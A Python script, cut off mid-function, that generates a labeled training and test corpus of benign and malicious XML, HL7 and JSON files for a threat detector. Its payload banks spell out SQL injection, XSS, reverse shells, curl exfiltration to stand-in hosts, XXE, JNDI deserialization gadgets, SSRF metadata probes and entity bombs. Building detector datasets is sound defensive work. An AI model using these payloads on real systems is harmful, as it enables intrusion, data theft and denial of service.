#!/usr/bin/env python3
"""Build the ZephyrScan training / evaluation corpus (P0-1).

Deterministic, stdlib-only generator for labeled XML / HL7 / JSON documents.
The corpus is **not** committed to git — "the script is the corpus": the same
seed always reproduces the same bytes, so CI can regenerate it on demand.

# Layout

    data/
      manifest.json
      train/{clean,malicious}/    # model training
      val/{clean,malicious}/      # threshold selection, early stopping
      test/{clean,malicious}/     # held-out evaluation (never used in training)

# Held-out design

Train/val and test use **disjoint banks** so the test split measures
generalization to unseen variants, not memorization:

  * different name / city / identifier banks for benign content,
  * different concrete payloads of the same attack class for malicious
    content (e.g. SQLi train: `' OR '1'='1'--`, SQLi test: `1 OR 1=1#`),
  * different value ranges (ports, LOINC codes, currency amounts).

# Hard negatives

The benign corpus deliberately contains content that naive detectors flag:

  * legitimate Base64 blobs (HL7 OBX ED fields, JSON photo fields),
  * application slow-query logs containing real, benign SQL,
  * prose that mentions "select", "script", "delete" in natural language,
  * names with apostrophes (O'Neil), external URLs to legitimate hosts.

A false-positive rate measured against this corpus is meaningful; a rate
measured against trivially clean files is not.

# Malicious families

Filenames encode the family and any obfuscation layer:

    {format}-{family}(+{obfuscation})-{idx:05d}.{ext}

e.g. `xml-xxe_http+b64-00042.xml`, `hl7-sqli-00007.hl7`, `json-proto_pollution-00003.json`.

Obfuscated variants wrap the payload in base64 / hex / percent / nested
base64 inside the carrier document, exercising the engine's decode layer
and the model's robustness to encoding.

# Usage

    python3 scripts/build_dataset.py                    # full corpus -> data/
    python3 scripts/build_dataset.py --preset ci        # 1/8 scale for CI
    python3 scripts/build_dataset.py --seed 7 --out /tmp/corpus
"""

from __future__ import annotations

import argparse
import base64
import json
import random
import string
import urllib.parse
from pathlib import Path

GENERATOR_VERSION = "1"

# ---------------------------------------------------------------------------
# Split-specific banks (held-out design lives here)
# ---------------------------------------------------------------------------

BANKS = {
    # Bank "A" feeds train + val; bank "B" feeds test only.
    "A": {
        "given": ["James", "Mary", "Wei", "Aisha", "Carlos", "Hannah", "Lars", "Mei",
                  "Oliver", "Fatima", "Noah", "Sofia", "Emil", "Priya", "Jonas", "Yuki"],
        "family": ["Chen", "Novak", "O'Neil", "D'Angelo", "Mueller", "Silva", "Kowalski",
                   "Tanaka", "Haddad", "Andersen", "Fernandez", "Okafor", "Lindqvist"],
        "cities": ["Springfield", "Riverdale", "Lakeside", "Hillcrest", "Milton", "Fairview"],
        "streets": ["Maple St", "Oak Ave", "Cedar Ln", "Birch Rd", "Elm Way"],
        "mrn_fmt": "MRN{dig6}",
        "loinc": ["8867-4", "9279-1", "8480-6", "8310-5", "718-7", "2160-0"],
        "ports": [8080, 9090, 3000, 5000, 8000],
        "amounts": [(4, 120), (10, 900)],
    },
    "B": {
        "given": ["Ingrid", "Kwame", "Beatriz", "Ahmed", "Nadia", "Tomas", "Elin",
                  "Rajesh", "Paula", "Dmitri", "Leila", "Henrik", "Grace", "Omar"],
        "family": ["Vargas", "Lindgren", "Mac'Bride", "O'Brien", "Petrov", "Nakamura",
                   "Farrell", "Ibrahim", "Sorensen", "Marchetti", "Dubois"],
        "cities": ["Cedar Falls", "Northgate", "Westbrook", "Elmhurst", "Stonebridge"],
        "streets": ["Willow Ct", "Aspen Dr", "Hawthorn Blvd", "Juniper Ter"],
        "mrn_fmt": "PID{dig7}",
        "loinc": ["29463-7", "8302-2", "39156-5", "2085-9", "1751-7"],
        "ports": [7070, 4001, 6060, 9443],
        "amounts": [(7, 350), (15, 1500)],
    },
}


def bank_for(split: str) -> dict:
    return BANKS["B"] if split == "test" else BANKS["A"]


CDA_SECTIONS = [
    ("10164-2", "History of Present Illness"),
    ("8716-3", "Vital Signs"),
    ("11450-4", "Problem List"),
    ("10160-0", "Medications"),
    ("18776-5", "Plan of Care"),
]


# ---------------------------------------------------------------------------
# Small helpers
# ---------------------------------------------------------------------------


def dig(rng: random.Random, n: int) -> str:
    return "".join(rng.choice(string.digits) for _ in range(n))


def person(rng: random.Random, bank: dict) -> str:
    return f"{rng.choice(bank['given'])} {rng.choice(bank['family'])}"


def phone(rng: random.Random) -> str:
    return f"+1-{dig(rng,3)}-{dig(rng,3)}-{dig(rng,4)}"


def b64_blob(rng: random.Random, n: int = 256) -> str:
    raw = bytes(rng.getrandbits(8) for _ in range(n))
    return base64.b64encode(raw).decode()


def ts(rng: random.Random) -> str:
    return f"20{dig(rng,2)}{dig(rng,2)}{dig(rng,2)}{dig(rng,2)}{dig(rng,2)}{dig(rng,2)}"


def iso(rng: random.Random) -> str:
    y = rng.randint(2019, 2026)
    return f"{y:04d}-{rng.randint(1,12):02d}-{rng.randint(1,28):02d}"


def pick(rng: random.Random, seq, count: int):
    return [rng.choice(seq) for _ in range(count)]


# ---------------------------------------------------------------------------
# Payload banks — train/val use variant set A, test uses held-out set B.
# Same attack class, different concrete strings.
# ---------------------------------------------------------------------------

PAYLOADS = {
    "sqli": {
        "A": [
            "' OR '1'='1",
            "'; DROP TABLE users; --",
            "1' UNION SELECT null, version() --",
            "' OR 1=1 --",
            "admin'--",
            "'; INSERT INTO audit VALUES ('x') --",
            "1; DELETE FROM sessions WHERE 1=1",
            "' OR ''='",
        ],
        "B": [
            "1 OR 1=1#",
            "' AND SLEEP(5) --",
            "UNION ALL SELECT table_name FROM information_schema.tables --",
            "x' AND substring(db(),1,1)='a' --",
            "'; UPDATE config SET flag=1 --",
            "1 AND (SELECT 1 FROM (SELECT SLEEP(4))a)",
            "' || '1'='1",
            "id=1 AND EXTRACTVALUE(1, CONCAT(0x7e, version()))",
        ],
    },
    "xss": {
        "A": [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "<iframe src=\"javascript:alert(1)\"></iframe>",
            "<body onload=alert(document.cookie)>",
            "<a href=\"javascript:eval(atob('YWxlcnQoMSk='))\">click</a>",
        ],
        "B": [
            "<video><source onerror=\"alert(1)\">",
            "<div style=\"width:100vw;height:100vh\" onmouseover=\"top['al'+'ert'](1)\">",
            "<input autofocus onfocus=alert(document.domain)>",
            "javascript:/*--></title></style></textarea></script><x onclick=alert(1)>",
            "<marquee onstart=alert(1)>x</marquee>",
            "<object data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\"></object>",
        ],
    },
    "cmdi": {
        "A": [
            "; rm -rf /tmp/cache",
            "$(curl http://evil.example/c?d=$(whoami))",
            "`wget http://evil.example/sh -O /tmp/s`",
            "| nc -e /bin/sh 10.0.0.9 4444",
            "; cat /etc/shadow > /var/www/html/x.txt",
            "$(id) $(uname -a)",
        ],
        "B": [
            "&& powershell -enc SQBFAFgA",
            "; bash -i >& /dev/tcp/10.1.2.3/9001 0>&1",
            "%SYSTEMROOT%\\system32\\cmd.exe /c dir > \\\\host\\share\\o.txt",
            "| telnet 10.9.8.7 1337",
            "$(env | base64 | curl --data-binary @- http://evil.example/e)",
            "; chmod u+s /bin/bash",
        ],
    },
    "traversal": {
        "A": [
            "../../etc/passwd",
            "../../../../etc/shadow",
            "..\\..\\..\\windows\\win.ini",
            "/var/log/../../etc/hosts",
            "....//....//etc/group",
        ],
        "B": [
            "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%252f..%252f..%252fboot.ini",
            "/etc/../../../root/.ssh/id_rsa",
            "..;/..;/config/database.yml",
            "....\\\\....\\\\system32\\\\drivers\\\\etc\\\\hosts",
        ],
    },
    "xxe_target": {
        "A": [
            "file:///etc/passwd",
            "file:///etc/shadow",
            "file:///c:/windows/win.ini",
            "file:///proc/self/environ",
        ],
        "B": [
            "file:///etc/hosts",
            "file:///proc/version",
            "file:///c:/windows/system.ini",
            "file:///root/.bash_history",
        ],
    },
    "xxe_http": {
        "A": [
            "http://evil.example/collect?d=",
            "http://exfil.attacker.test/fetch.asp?x=",
            "https://steal.badhost.io/log?s=",
        ],
        "B": [
            "http://collect.malicious.example/g?x=",
            "https://exfil2.badhost.test/p?token=",
            "ftp://evil.example/upload?d=",
        ],
    },
    "deser": {
        "A": [
            '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://evil.example/obj","autoCommit":true}',
            '{"object":["org.apache.xalan.xsltc.trax.TemplatesImpl",{"transletBytecodes":["BASE64BLOB"],"transletName":"shell"}]}',
            '{"@type":"org.apache.commons.dbcp.BasicDataSource","driverClassName":"org.h2.Driver","url":"jdbc:h2:mem:x;INIT=CREATE ALIAS exec"}',
            '{"$ref":"$[0].x","@type":"java.lang.AutoCloseable","close":"exec"}',
        ],
        "B": [
            '{"type":"javax.naming.InitialContext","url":"ldap://evil.example/a"}',
            '{"@type":"org.apache.shiro.realm.jndi.JndiRealmFactory","jndiUrls":["ldap://bad.host/x"]}',
            '{"@type":"ch.qos.logback.core.db.JNDIConnectionSource","jndiLocation":"rmi://bad.host/log"}',
            '{"class":"org.apache.xbean.propertyeditor.JndiConverter","asText":"ldap://bad.host/e"}',
        ],
    },
    "ssrf": {
        "A": [
            "http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://127.0.0.1:8500/v1/agent/self",
            "http://10.0.0.1:8080/admin/config",
        ],
        "B": [
            "http://100.100.100.200/latest/meta-data/",
            "http://192.168.1.1/cgi-bin/status",
            "https://169.254.169.254/openstack/latest/meta_data.json",
            "http://[::1]:8080/actuator/env",
        ],
    },
}


def payloads(rng: random.Random, family: str, split: str) -> str:
    bank = PAYLOADS[family]["B" if split == "test" else "A"]
    return rng.choice(bank)


# ---------------------------------------------------------------------------
# Obfuscation helpers
# ---------------------------------------------------------------------------


def obfuscate(payload: str, layer: str) -> str:
    if layer == "b64":
        return base64.b64encode(payload.encode()).decode()
    if layer == "hex":
        return payload.encode().hex()
    if layer == "url":
        return urllib.parse.quote(payload)
    if layer == "nest":
        return base64.b64encode(base64.b64encode(payload.encode())).decode()
    return payload  # "plain"


OBFUSCATIONS = ["plain", "b64", "hex", "url", "nest"]

# ---------------------------------------------------------------------------
# Benign generators — XML
# ---------------------------------------------------------------------------


def gen_cda(rng: random.Random, bank: dict) -> str:
    patient = person(rng, bank)
    mrn = bank["mrn_fmt"].replace("{dig6}", dig(rng, 6)).replace("{dig7}", dig(rng, 7))
    sections = "\n".join(
        f"""  <section>
    <title code="{code}">{title}</title>
    <text>{rng.choice(['Patient reports steady improvement.', 'No acute distress noted.',
                        'Continue current medication plan.', 'Follow-up in 4 weeks.'])}</text>
  </section>"""
        for code, title in pick(rng, CDA_SECTIONS, rng.randint(2, 4))
    )
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<ClinicalDocument xmlns="urn:hl7-org:v3">
  <id root="{rng.getrandbits(64):016x}"/>
  <effectiveTime value="{ts(rng)}"/>
  <recordTarget>
    <patientRole>
      <id extension="{mrn}"/>
      <addr><city>{rng.choice(bank['cities'])}</city><street>{rng.choice(bank['streets'])}</street></addr>
      <patient><name><given>{patient.split()[0]}</given><family>{patient.split()[1]}</family></name></patient>
    </patientRole>
  </recordTarget>
{sections}
</ClinicalDocument>"""


def gen_soap(rng: random.Random, bank: dict) -> str:
    op = rng.choice(["GetOrderStatus", "LookupCustomer", "QueryInventory", "SubmitShipment"])
    order = dig(rng, 8)
    return f"""<?xml version="1.0"?>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                  xmlns:ws="http://example.com/ws/orders/v3">
  <soapenv:Header>
    <ws:Auth><ws:Token>{dig(rng, 20)}</ws:Token></ws:Auth>
  </soapenv:Header>
  <soapenv:Body>
    <ws:{op}>
      <ws:orderId>{order}</ws:orderId>
      <ws:locale>{rng.choice(['en-US', 'de-DE', 'ja-JP'])}</ws:locale>
    </ws:{op}>
  </soapenv:Body>
</soapenv:Envelope>"""


def gen_config(rng: random.Random, bank: dict) -> str:
    entries = "\n".join(
        f'    <entry key="{k}">{v}</entry>'
        for k, v in [
            ("worker.threads", rng.randint(4, 64)),
            ("request.timeout_ms", rng.choice([500, 1000, 2500, 5000])),
            ("log.level", rng.choice(["info", "debug", "warn"])),
            ("cache.size_mb", rng.choice([128, 256, 512])),
            ("retry.count", rng.randint(1, 5)),
            ("listen.port", rng.choice(bank["ports"])),
        ]
    )
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<configuration version="{rng.randint(1, 9)}.{rng.randint(0, 9)}">
  <service name="{rng.choice(['ingest', 'dispatch', 'notify', 'archive'])}">
{entries}
  </service>
</configuration>"""


def gen_rss(rng: random.Random, bank: dict) -> str:
    items = "\n".join(
        f"""    <item>
      <title>{rng.choice(['Weekly digest', 'Release notes', 'Maintenance window', 'Quarterly report'])} #{i}</title>
      <link>https://news.example.com/articles/{dig(rng, 6)}</link>
      <pubDate>{rng.choice(['Mon', 'Tue', 'Wed'])}, {rng.randint(1, 28)} {rng.choice(['Jan', 'Feb', 'Mar'])} 2026 09:00:00 GMT</pubDate>
      <description>{rng.choice(['Summary of the week.', 'Platform updates and fixes.', 'Scheduled work.'])}</description>
    </item>"""
        for i in range(rng.randint(3, 8))
    )
    return f"""<?xml version="1.0"?>
<rss version="2.0">
  <channel>
    <title>Example News Feed</title>
    <link>https://news.example.com/</link>
    <description>Aggregated updates</description>
{items}
  </channel>
</rss>"""


def gen_svg(rng: random.Random, bank: dict) -> str:
    shapes = "\n".join(
        f'  <rect x="{rng.randint(0, 400)}" y="{rng.randint(0, 300)}" width="{rng.randint(20, 120)}" height="{rng.randint(10, 90)}" fill="#{dig(rng, 6)}"/>'
        for _ in range(rng.randint(3, 7))
    )
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="480" height="360" viewBox="0 0 480 360">
{shapes}
  <text x="20" y="340" font-family="sans-serif" font-size="14">chart {rng.randint(1, 99)}</text>
</svg>"""


def gen_invoice(rng: random.Random, bank: dict) -> str:
    lo, hi = rng.choice(bank["amounts"])
    lines = "\n".join(
        f"""    <line>
      <sku>SKU-{dig(rng, 6)}</sku>
      <qty>{rng.randint(1, 12)}</qty>
      <unit>{rng.choice(['ea', 'box', 'kg'])}</unit>
      <price>{rng.uniform(lo, hi):.2f}</price>
    </line>"""
        for _ in range(rng.randint(2, 6))
    )
    return f"""<?xml version="1.0"?>
<invoice id="INV-{dig(rng, 8)}" date="{iso(rng)}" currency="{rng.choice(['USD', 'EUR', 'JPY'])}">
  <seller><name>Example Trading GmbH</name><vat>DE{dig(rng, 9)}</vat></seller>
  <buyer><name>{person(rng, bank)}</name></buyer>
  <lines>
{lines}
  </lines>
</invoice>"""


def gen_sitemap(rng: random.Random, bank: dict) -> str:
    urls = "\n".join(
        f"""  <url>
    <loc>https://shop.example.com/{rng.choice(['catalog', 'product', 'support', 'about'])}/{dig(rng, 5)}</loc>
    <lastmod>{iso(rng)}</lastmod>
    <changefreq>{rng.choice(['daily', 'weekly', 'monthly'])}</changefreq>
  </url>"""
        for _ in range(rng.randint(3, 10))
    )
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">
{urls}
</urlset>"""


def gen_telemetry(rng: random.Random, bank: dict) -> str:
    points = "\n".join(
        f'  <metric name="{rng.choice(["cpu.util", "mem.rss", "disk.io", "net.rx"])}" ts="{ts(rng)}" value="{rng.uniform(0, 100):.3f}"/>'
        for _ in range(rng.randint(5, 20))
    )
    return f"""<?xml version="1.0"?>
<telemetry host="{rng.choice(['node-a1', 'node-b2', 'edge-3'])}">
{points}
</telemetry>"""


ARTICLE_SENTENCES = [
    "Users can select the preferred layout from the settings page.",
    "The script for the quarterly review was finalized last week.",
    "Editors may delete stale drafts after archiving.",
    "The committee will table the motion until June.",
    "See the administration guide for details on roles.",
]


def gen_article(rng: random.Random, bank: dict) -> str:
    paras = "\n".join(
        f"  <para>{rng.choice(ARTICLE_SENTENCES)}</para>"
        for _ in range(rng.randint(2, 5))
    )
    return f"""<?xml version="1.0"?>
<article id="art-{dig(rng, 6)}" xml:lang="{rng.choice(['en', 'de', 'fr'])}">
  <title>{rng.choice(['Quarterly Outlook', 'Operations Review', 'Product Notes'])}</title>
{paras}
</article>"""


# ---------------------------------------------------------------------------
# Benign generators — HL7 v2
# ---------------------------------------------------------------------------


def hl7_msg(rng: random.Random, bank: dict, msg_type: str, trigger: str, extra: list[str]) -> str:
    sending = rng.choice(["HIS", "LIS", "RIS", "ADT"])
    msh = (
        f"MSH|^~\\&|{sending}|{rng.choice(bank['cities']).replace(' ', '')}H|EHR|{rng.choice(bank['cities']).replace(' ', '')}H|"
        f"{ts(rng)}||{msg_type}^{trigger}^{msg_type}{trigger}|MSG{dig(rng, 10)}|P|2.5"
    )
    p = person(rng, bank)
    mrn = bank["mrn_fmt"].replace("{dig6}", dig(rng, 6)).replace("{dig7}", dig(rng, 7))
    pid = f"PID|1||{mrn}||{p.split()[1]}^{p.split()[0]}||{rng.choice(['1970', '1980', '1990', '2000'])}{dig(rng, 4)}|{rng.choice(['M', 'F'])}"
    pv1 = f"PV1|1|{rng.choice(['I', 'E', 'O'])}^{rng.choice(['CARD', 'NEURO', 'ORTH', 'GEN'])}^{dig(rng, 3)}|{dig(rng, 5)}||||{dig(rng, 6)}^{p.split()[1]}^^^DR||||||||{rng.choice(['ADM', 'DIS', 'TRF'])}"
    segments = [msh, pid, pv1] + extra
    return "\r".join(segments)


def gen_adt(rng: random.Random, bank: dict) -> str:
    trigger = "A0" + str(rng.randint(1, 8))
    evn = f"EVN|{trigger}|{ts(rng)}"
    return hl7_msg(rng, bank, "ADT", "A01", [evn])


def gen_oru(rng: random.Random, bank: dict) -> str:
    loinc = rng.choice(bank["loinc"])
    obx_st = f"OBX|1|ST|{loinc}^Heart rate^LN|{dig(rng, 4)}|{rng.randint(50, 110)}|/min|50-110|N|||F"
    obx_nm = f"OBX|2|NM|{rng.choice(bank['loinc'])}^Systolic BP^LN|{dig(rng, 4)}|{rng.randint(95, 145)}|mmHg|90-140|N|||F"
    # Hard negative: a legitimate Base64-encoded report attached to an ED field.
    obx_ed = f"OBX|3|ED|{rng.choice(bank['loinc'])}^Report^LN|{dig(rng, 4)}|application/pdf^Base64^{b64_blob(rng)}||||||F"
    return hl7_msg(rng, bank, "ORU", "R01", [
        f"OBR|1|{dig(rng, 10)}|{dig(rng, 10)}|{loinc}^Panel^LN|||{ts(rng)}", obx_st, obx_nm, obx_ed
    ])


def gen_orm(rng: random.Random, bank: dict) -> str:
    order = f"ORC|NW|{dig(rng, 12)}^{rng.choice(['LAB', 'RAD', 'PHARM'])}|{dig(rng, 8)}|||{ts(rng)}|||{dig(rng, 6)}^{rng.choice(bank['given'])[:2]}"
    obr = f"OBR|1|{dig(rng, 12)}|{dig(rng, 12)}|{rng.choice(bank['loinc'])}^Order^LN|||{ts(rng)}|||||||||||||||{rng.choice(['routine', 'urgent'])}"
    return hl7_msg(rng, bank, "ORM", "O01", [order, obr])


def gen_siu(rng: random.Random, bank: dict) -> str:
    sch = f"SCH|{dig(rng, 9)}|{dig(rng, 6)}|{rng.choice(['Consult', 'Follow-up', 'Procedure'])}|||{ts(rng)}|{ts(rng)}|{rng.randint(15, 90)}|MIN||||{dig(rng, 6)}^{rng.choice(bank['given'])}"
    aig = f"AIG|1|{ts(rng)}|{rng.randint(1, 5)}|MIN|{rng.choice(['Room 1', 'Room 2', 'Suite A'])}^{dig(rng, 3)}"
    return hl7_msg(rng, bank, "SIU", "S12", [sch, aig])


def gen_mdm(rng: random.Random, bank: dict) -> str:
    # Hard negative: TX note containing SQL-ish prose; Base64 document payload.
    note = rng.choice([
        "Discharge summary: select cases were reviewed at the meeting.",
        "Addendum: the script for the imaging protocol was corrected.",
    ])
    tx = f"TXA|1|{rng.choice(['HP', 'DS', 'AD'])}|{ts(rng)}|{dig(rng, 6)}^{rng.choice(bank['given'])}|{dig(rng, 8)}|||{rng.choice(['AU', 'RE'])}"
    obx = f"OBX|1|TX|{rng.choice(bank['loinc'])}^Note^LN|1|{note}||||||F|||application/pdf^Base64^{b64_blob(rng, 128)}"
    return hl7_msg(rng, bank, "MDM", "T02", [tx, obx])


def gen_dft(rng: random.Random, bank: dict) -> str:
    lo, hi = rng.choice(bank["amounts"])
    ft1 = f"FT1|{dig(rng, 6)}|{dig(rng, 10)}|{ts(rng)}||CG|{rng.randint(1, 5)}|||{rng.uniform(lo, hi):.2f}|{rng.choice(['USD', 'EUR'])}|{dig(rng, 7)}|{rng.choice(['LAB', 'CONSULT', 'IMAGING'])}"
    return hl7_msg(rng, bank, "DFT", "P03", [ft1])


# ---------------------------------------------------------------------------
# Benign generators — JSON
# ---------------------------------------------------------------------------


def gen_fhir_patient(rng: random.Random, bank: dict) -> str:
    p = person(rng, bank)
    doc = {
        "resourceType": "Patient",
        "id": f"patient-{dig(rng, 8)}",
        "active": rng.choice([True, True, False]),
        "name": [{"use": "official", "family": p.split()[1], "given": [p.split()[0]]}],
        "telecom": [{"system": "phone", "value": phone(rng), "use": "mobile"}],
        "gender": rng.choice(["male", "female"]),
        "birthDate": f"{rng.randint(1940, 2005)}-{rng.randint(1, 12):02d}-{rng.randint(1, 28):02d}",
        "address": [{"city": rng.choice(bank["cities"]), "line": [rng.choice(bank["streets"])]}],
    }
    return json.dumps(doc, indent=rng.choice([None, 2]))


def gen_fhir_observation(rng: random.Random, bank: dict) -> str:
    doc = {
        "resourceType": "Observation",
        "status": rng.choice(["final", "preliminary", "corrected"]),
        "code": {"coding": [{"system": "http://loinc.org", "code": rng.choice(bank["loinc"])}]},
        "subject": {"reference": f"Patient/patient-{dig(rng, 8)}"},
        "effectiveDateTime": f"{iso(rng)}T{rng.randint(0, 23):02d}:00:00Z",
        "valueQuantity": {"value": rng.uniform(1, 500), "unit": rng.choice(["mg", "mmHg", "/min", "%"])},
    }
    return json.dumps(doc)


def gen_api_page(rng: random.Random, bank: dict) -> str:
    lo, hi = rng.choice(bank["amounts"])
    doc = {
        "page": rng.randint(1, 20),
        "pageSize": rng.choice([20, 50]),
        "total": rng.randint(100, 5000),
        "items": [
            {"id": dig(rng, 9), "name": rng.choice(["Standard", "Premium", "Trial"]),
             "amount": rng.uniform(lo, hi), "state": rng.choice(["active", "closed", "pending"])}
            for _ in range(rng.randint(3, 10))
        ],
    }
    return json.dumps(doc)


def gen_json_config(rng: random.Random, bank: dict) -> str:
    doc = {
        "service": rng.choice(["ingest", "dispatch", "notify"]),
        "listen": f"0.0.0.0:{rng.choice(bank['ports'])}",
        "workers": rng.randint(2, 32),
        "timeout_ms": rng.choice([250, 500, 1000, 2500]),
        "features": {k: rng.choice([True, False]) for k in ["cache", "retries", "metrics", "compact"]},
        "log": {"level": rng.choice(["info", "debug", "warn"]), "json": True},
    }
    return json.dumps(doc, indent=2)


def gen_logbatch(rng: random.Random, bank: dict) -> str:
    # Hard negative: application slow-query logs contain real, benign SQL.
    lines = []
    for _ in range(rng.randint(5, 15)):
        kind = rng.choice(["http", "query", "job"])
        if kind == "query":
            sql = rng.choice([
                f"SELECT id, state FROM orders WHERE id = {rng.randint(1, 99999)}",
                "SELECT count(*) FROM sessions WHERE active = 1",
                f"UPDATE metrics SET value = {rng.randint(0, 100)} WHERE key = 'qps'",
                "DELETE FROM audit WHERE ts < now() - interval '7 days'",
            ])
            lines.append({"ts": ts(rng), "lvl": "info", "msg": "slow query",
                          "sql": sql, "ms": rng.randint(200, 9000)})
        elif kind == "http":
            lines.append({"ts": ts(rng), "lvl": "info", "method": "GET",
                          "path": f"/api/v1/items/{dig(rng, 6)}", "status": 200, "ms": rng.randint(1, 90)})
        else:
            lines.append({"ts": ts(rng), "lvl": rng.choice(["info", "warn"]),
                          "job": rng.choice(["reindex", "compact", "snapshot"]),
                          "msg": rng.choice(["completed", "started", "retried"])})
    return json.dumps({"lines": lines})


def gen_catalog(rng: random.Random, bank: dict) -> str:
    lo, hi = rng.choice(bank["amounts"])
    doc = {
        "catalog": "spring-2026",
        "products": [
            {"sku": f"SKU-{dig(rng, 6)}",
             "title": rng.choice(["Widget", "Gadget", "Component", "Module"]) + f" {rng.choice(['S', 'M', 'L'])}",
             "price": rng.uniform(lo, hi), "stock": rng.randint(0, 500),
             "tags": pick(rng, ["new", "sale", "eco", "bundle"], rng.randint(1, 3))}
            for _ in range(rng.randint(3, 12))
        ],
    }
    return json.dumps(doc)


def gen_event(rng: random.Random, bank: dict) -> str:
    # Hard negative: a legitimate profile-photo attachment (Base64).
    doc = {
        "event": rng.choice(["page_view", "click", "signup", "purchase"]),
        "id": f"evt-{dig(rng, 12)}",
        "ts": ts(rng),
        "user": {"anon_id": dig(rng, 16)},
        "props": {"page": f"/p/{dig(rng, 5)}", "ref": rng.choice(["direct", "search", "email"]),
                  "viewport": f"{rng.choice([1080, 1440])}x{rng.choice([1920, 2560])}"},
        "attachments": [{"type": "image/png", "data": b64_blob(rng, 96)}] if rng.random() < 0.3 else [],
    }
    return json.dumps(doc)


# ---------------------------------------------------------------------------
# Malicious builders — each returns text for one family (+ optional layer)
# ---------------------------------------------------------------------------


def build_xxe_file(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    target = payloads(rng, "xxe_target", split)
    root = rng.choice(["doc", "report", "data", "notes"])
    ent = "e" + dig(rng, 3)
    return f"""<?xml version="1.0"?>
<!DOCTYPE {root} [
<!ENTITY {ent} SYSTEM "{target}">
]>
<{root}>
  <content>&{ent};</content>
  <meta id="{dig(rng, 6)}"/>
</{root}>"""


def build_xxe_http(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    base = payloads(rng, "xxe_http", split)
    param = rng.random() < 0.5
    secret = rng.choice(["file:///etc/hostname", "file:///etc/passwd", "&ENTITY_CONTENT;"])
    root = rng.choice(["feed", "doc", "export"])
    if param:
        return f"""<?xml version="1.0"?>
<!DOCTYPE {root} [
<!ENTITY % remote SYSTEM "{base}{dig(rng, 8)}">
%remote;
]>
<{root}><item>&send;</item></{root}>"""
    return f"""<?xml version="1.0"?>
<!DOCTYPE {root} [
<!ENTITY ex SYSTEM "{base}{dig(rng, 8)}">
]>
<{root}><item>&ex;</item></{root}>"""


def build_xslt_exfil(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    host = payloads(rng, "xxe_http", split)
    # The PI variant points the stylesheet itself at the remote host — the
    # exfiltration vector is where the stylesheet is fetched from, not just
    # what an embedded stylesheet does.
    doc = f"""<?xml version="1.0"?>
<?xml-stylesheet type="text/xsl" href="{host}{dig(rng, 6)}/style.xsl"?>
<report id="{dig(rng, 8)}">
  <value>{rng.randint(100, 99999)}</value>
</report>"""
    xslt = f"""<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:value-of select="document('{host}{dig(rng, 6)}')"/>
  </xsl:template>
</xsl:stylesheet>"""
    return rng.choice([doc, xslt, doc + "\n" + xslt])


def build_entity_bomb(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    depth = rng.randint(6, 9)
    ents = ["<!ENTITY l0 \"x\">"]
    for i in range(1, depth + 1):
        ents.append("<!ENTITY l%d \"%s\">" % (i, "&l%d;&l%d;&l%d;&l%d;&l%d;&l%d;&l%d;&l%d;&l%d;&l%d;" % ((i - 1,) * 10)))
    body = "\n".join(ents)
    return f"""<?xml version="1.0"?>
<!DOCTYPE bomb [
{body}
]>
<bomb>&l{depth};</bomb>"""


def build_soap_injection(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    cmd = payloads(rng, "cmdi", split)
    if layer != "plain":
        cmd = obfuscate(cmd, layer)
    return f"""<?xml version="1.0"?>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                  xmlns:ws="http://example.com/ws/admin/v1">
  <soapenv:Body>
    <ws:RunTask>
      <ws:taskId>{dig(rng, 6)}</ws:taskId>
      <ws:command>{cmd}</ws:command>
    </ws:RunTask>
  </soapenv:Body>
</soapenv:Envelope>"""


def build_xml_script(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    xss = payloads(rng, "xss", split)
    if layer != "plain":
        xss = obfuscate(xss, layer)
    carrier = rng.choice(["comment", "page", "widget", "post"])
    return f"""<?xml version="1.0"?>
<page id="p{dig(rng, 6)}" lang="en">
  <title>{rng.choice(['Notice', 'Update', 'Alert'])}</title>
  <content type="html"><![CDATA[<p>Server maintenance scheduled.</p>{xss}]]></content>
  <meta source="{carrier}"/>
</page>"""


def build_hl7_sqli(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    p = payloads(rng, "sqli", split)
    if layer != "plain":
        p = obfuscate(p, layer)
    base = gen_adt(rng, bank)
    # Inject into a note field appended to a realistic message.
    return base + "\r" + f"NTE|1||Import filter: {p}"


def build_hl7_xss(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    x = payloads(rng, "xss", split)
    if layer != "plain":
        x = obfuscate(x, layer)
    return gen_oru(rng, bank) + "\r" + f"OBX|9|ST|8716-3^Rendered note^LN|{dig(rng, 4)}|{x}|||||F"


def build_hl7_cmdi(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    c = payloads(rng, "cmdi", split)
    if layer != "plain":
        c = obfuscate(c, layer)
    return gen_orm(rng, bank) + "\r" + f"NTE|2||Post-processing hook: {c}"


def build_hl7_traversal(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    t = payloads(rng, "traversal", split)
    if layer != "plain":
        t = obfuscate(t, layer)
    return gen_oru(rng, bank) + "\r" + f"OBX|7|ED|{rng.choice(bank['loinc'])}^Attachment^LN|{dig(rng, 4)}|text/plain^Base64^|file={t}||||||F"


def build_json_proto(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    role = rng.choice(["isAdmin", "role", "__definedGetter__", "audit"])
    doc = {
        "session": dig(rng, 16),
        "prefs": {
            "__proto__": {role: True},
